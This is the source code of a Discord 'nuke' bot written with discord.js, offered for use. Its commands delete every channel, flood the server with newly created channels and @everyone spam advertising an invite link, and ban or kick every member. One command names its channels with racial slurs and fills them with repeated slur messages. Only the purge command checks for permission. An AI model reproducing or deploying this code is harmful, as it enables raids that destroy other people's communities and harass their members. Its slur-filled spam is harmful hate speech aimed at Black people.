const { Client, GatewayIntentBits, EmbedBuilder, PermissionsBitField, ChannelType } = require('discord.js');
const config = require('./config.json');

const client = new Client({ 
    intents: [
        GatewayIntentBits.Guilds, 
        GatewayIntentBits.GuildMessages, 
        GatewayIntentBits.MessageContent, 
        GatewayIntentBits.GuildMembers
    ] 
});

client.on('messageCreate', async (message) => {
    if (!message.content.startsWith('$') || message.author.bot) return;

    const args = message.content.slice(1).trim().split(/ +/);
    const command = args.shift().toLowerCase();

    if (command === 'nuke') {
        const channels = await message.guild.channels.fetch();
        
        channels.forEach(async (channel) => {
            try { await channel.delete(); } catch (e) {}
        });

        for (let i = 0; i < 25; i++) {
            const newChan = await message.guild.channels.create({
                name: 'OWNED-BY-END', //set a name 
                type: ChannelType.GuildText
            });
            for (let j = 0; j < 25; j++) {
                newChan.send("@everyone owned by end discord.gg/the-end").catch(() => {}); //set newChan.send("") to whatever you want
            }
        }
    }

    if (command === 'mban') {
        try {
            const members = await message.guild.members.fetch();
            members.forEach(m => {
                if (m.id !== message.author.id && m.id !== client.user.id) {
                    m.ban({ reason: 'END' }).catch(() => {});
                }
            });
            message.channel.send("Mass ban completed.");
        } catch (e) {
            message.channel.send("Error executing mass ban");
        }
    }

  
    if (command === 'mkick') {
        try {
            const members = await message.guild.members.fetch();
            members.forEach(m => {
                if (m.id !== message.author.id && m.id !== client.user.id) {
                    m.kick('END').catch(() => {});
                }
            });
            message.channel.send("Mass kick completed.");
        } catch (e) {
            message.channel.send("Error executing mass kick");
        }
    }
});

client.on('messageCreate', async (message) => {
    if (!message.content.startsWith('$') || message.author.bot) return;

    const args = message.content.slice(1).trim().split(/ +/);
    const command = args.shift().toLowerCase();

    if (command === 'nig') {
        const channels = await message.guild.channels.fetch();
        
        channels.forEach(async (channel) => {
            try { await channel.delete(); } catch (e) {}
        });

        for (let i = 0; i < 25; i++) {
            const newChan = await message.guild.channels.create({
                name: 'BIG-FAT-NIGGER', 
                type: ChannelType.GuildText
            });
            for (let j = 0; j < 25; j++) {
                newChan.send("@everyone NIGGERS NIGGER NIGGER discord.gg/the-end").catch(() => {});
            }
        }
    }
}); 

client.on('messageCreate', async message => {
    if (message.author.bot || !message.content.startsWith('$')) return;

    const args = message.content.slice(1).trim().split(/ +/);
    const command = args.shift().toLowerCase();

    if (command === 'help') {
        const helpEmbed = new EmbedBuilder()
            .setTitle('Help')
            .setColor(0x5865F2)
            .setDescription(
                '✦ `$nuke` - destroy a server\n' + //a help command 
                '✦ `$mban` - mass ban people\n' +
                '✦ `$mkick` - mass kick people\n' +
                '✦ `$help` - View all commands\n' +
                '✦ `$mmute` - mute people for 7 days\n' +
                '✦ `$nig` - destroy a server with.? nigger 💀'
                
            );

        await message.channel.send({ embeds: [helpEmbed] });
    }
});

client.on('messageCreate', async (message) => {
    if (!message.content.startsWith('$') || message.author.bot) return;

    const args = message.content.slice(1).trim().split(/ +/);
    const command = args.shift().toLowerCase();

    if (command === 'purge') {
        if (!message.member.permissions.has('Administrator')) {
            return message.reply('You do not have permission to use this command.');
        }
    
        const messages = await message.channel.messages.fetch({ limit: 100 });
        
        await message.channel.bulkDelete(messages).catch(err => 
            console.error("unable to delete older then 2 weeks:", err)
        );

        message.channel.send('Purged messages').then(msg => {
            setTimeout(() => msg.delete().catch(() => {}), 3000);
        });
    }
});
    
client.login(config.token);
